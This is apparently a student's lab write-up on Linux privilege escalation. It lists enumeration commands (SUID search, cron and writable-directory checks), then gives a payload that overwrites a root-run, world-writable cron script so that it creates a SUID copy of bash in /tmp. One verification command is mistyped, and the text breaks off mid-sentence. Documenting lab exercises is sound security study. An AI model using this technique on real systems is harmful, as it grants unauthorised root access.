# Enumeration

Manual enumeration before any exploitations. 

**Commands ran**

To check user

`id; sudo -l`

SUID binaries

`find / -perm -4000 -type f 2>/dev/null`

Cron jobs

`ls -la /etc/cron.d/`

# World-writable directories

`find /opt /usr/local /etc -writable -type d 2>/dev/null`

# Check lab-specific paths
```
ls -la /opt/lab/bin/
cat /etc/profile.d/lab-path.sh
ls -ld /etc/update-motd.d/
```


<img width="889" height="320" alt="image" src="https://github.com/user-attachments/assets/901404d7-184e-4d11-a137-5f342f516502" />

# V1 = Writable Cron Script (backup.sh)

Vulnerability: World-Writable script executed by root cron

## Steps

1. Overwrite `backup.sh` with a payload that copies `/bin/bash` and sets the SUID bit:

```
cat > /opt/lab/bin/backup.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
```

2. Wait for the cron to fire, then verify with this: 


` ls `la /tmp/rootshell`

Spawn the root shell and then continue to 
